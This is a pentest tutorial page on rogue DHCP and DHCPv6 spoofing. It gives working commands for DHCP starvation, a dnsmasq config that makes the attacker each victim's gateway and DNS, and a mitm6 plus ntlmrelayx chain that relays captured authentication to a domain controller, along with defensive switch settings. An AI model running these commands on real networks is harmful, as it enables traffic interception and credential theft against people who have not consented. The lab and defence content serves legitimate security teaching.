# DHCP Spoofing (Rogue DHCP / DHCPv6)

Answer DHCP faster than — or instead of — the real server and you dictate a
victim's IP, gateway and DNS: a clean MITM primitive that never touches ARP. On
dual-stack networks, rogue DHCPv6 / Router Advertisements (mitm6) is often the
*easiest* takeover on the LAN.

**For learning and authorised testing only — systems you own or have written permission to test.**

Contents: how it works · lab setup · rogue DHCP (v4) · IPv6 takeover · walkthrough ·
detection & defense · advanced.

---

## How it works

```text
DHCPv4 is first-answer-wins broadcast (DORA):
  Discover -> Offer -> Request -> Ack
A rogue server that answers first (or after you starve the real pool) sets the
client's default gateway (option 3) and DNS (option 6) to YOU -> all its traffic
routes through you.

IPv6: Windows prefers IPv6 and auto-configures from Router Advertisements + DHCPv6.
A rogue RA/DHCPv6 makes you the default route and DNS with no ARP, often unmonitored.
```

## Lab setup

```text
Attacker (Kali)  192.168.56.10
Victim           192.168.56.20
Real DHCP/gw     192.168.56.1
```

## Rogue DHCP (v4)

Optionally starve the real server first so it can't answer (DHCP starvation lives
in **MAC Flooding & Layer-2 Attacks**):

```bash
sudo dhcpstarv -i eth0        # or: sudo yersinia dhcp -attack 1 -interface eth0
```

Serve your own with dnsmasq — `rogue-dhcp.conf`:

```ini
interface=eth0
dhcp-range=192.168.56.100,192.168.56.150,1h
dhcp-option=3,192.168.56.10      # gateway = you
dhcp-option=6,192.168.56.10      # DNS = you
```
```bash
sudo sysctl -w net.ipv4.ip_forward=1
sudo dnsmasq -d -C rogue-dhcp.conf
# new/renewing clients now route + resolve through you -> pair with DNS Spoofing
```

## IPv6 takeover (mitm6) — usually the easy win

```bash
sudo mitm6 -d lab.local          # answer DHCPv6, become the victim's IPv6 DNS
sudo impacket-ntlmrelayx -6 -t ldaps://dc01.lab.local -wh fakewpad.lab.local --delegate-access
# captured auth -> relay -> AD (see LLMNR/NBT-NS/mDNS Poisoning + Active Directory)
```

---

## Walkthrough — become a victim's gateway + DNS

**1. Start the rogue server (and forwarding):**

```bash
$ sudo sysctl -w net.ipv4.ip_forward=1
$ sudo dnsmasq -d -C rogue-dhcp.conf
dnsmasq-dhcp: DHCP, IP range 192.168.56.100 -- 192.168.56.150, lease time 1h
```

**2. Victim renews its lease** (reboot, reconnect, or `ipconfig /renew`):

```bash
dnsmasq-dhcp: DHCPDISCOVER(eth0) b8:27:eb:1a:2b:3c
dnsmasq-dhcp: DHCPOFFER(eth0) 192.168.56.100 b8:27:eb:1a:2b:3c
dnsmasq-dhcp: DHCPACK(eth0) 192.168.56.100 victim
```

**3. Victim's config now points at you:**

```text
victim> ipconfig /all
   Default Gateway . . . . . : 192.168.56.10      # you
   DNS Servers . . . . . . . : 192.168.56.10      # you
```

**4.** Combine with **DNS Spoofing** to redirect names, or just capture/forward.
Restore by stopping dnsmasq and letting the real server re-lease (or force renew).

## Detection & defense (blue team)

```text
DHCP snooping    switch trusts DHCP offers ONLY from the real server's uplink port (primary fix)
RA Guard         block rogue IPv6 Router Advertisements
DHCPv6 Guard     block rogue DHCPv6 (stops mitm6)
Port security    + 802.1X so an unauthorised port can't serve anything
Detection        two DHCP servers on a segment; clients suddenly handed an unexpected gateway/DNS
```

Cisco:

```text
ip dhcp snooping
ip dhcp snooping vlan 10
interface Gi0/1
 ip dhcp snooping trust          # the REAL server's uplink only
ipv6 nd raguard policy HOST      # + apply on access ports for RA Guard
```

## Advanced

- **Selective leasing** — answer only the target MAC in dnsmasq
  (`dhcp-host=<mac>,192.168.56.100`) to stay quiet.
- **Option injection** — hand out a malicious WPAD (option 252) or NTP/boot
  options, not just gateway/DNS.
- **IPv6-first reality** — on modern Windows, mitm6 frequently wins before DHCPv4
  even matters; always check the v6 path.

> Pairs with **DNS Spoofing** (redirect once you're their resolver), **LLMNR/
> NBT-NS/mDNS Poisoning** (relay the captured auth), and **MAC Flooding & Layer-2
> Attacks** (starvation to clear the real pool).

---

<div align="center">

**Author / Gresa Hisa**

</div>
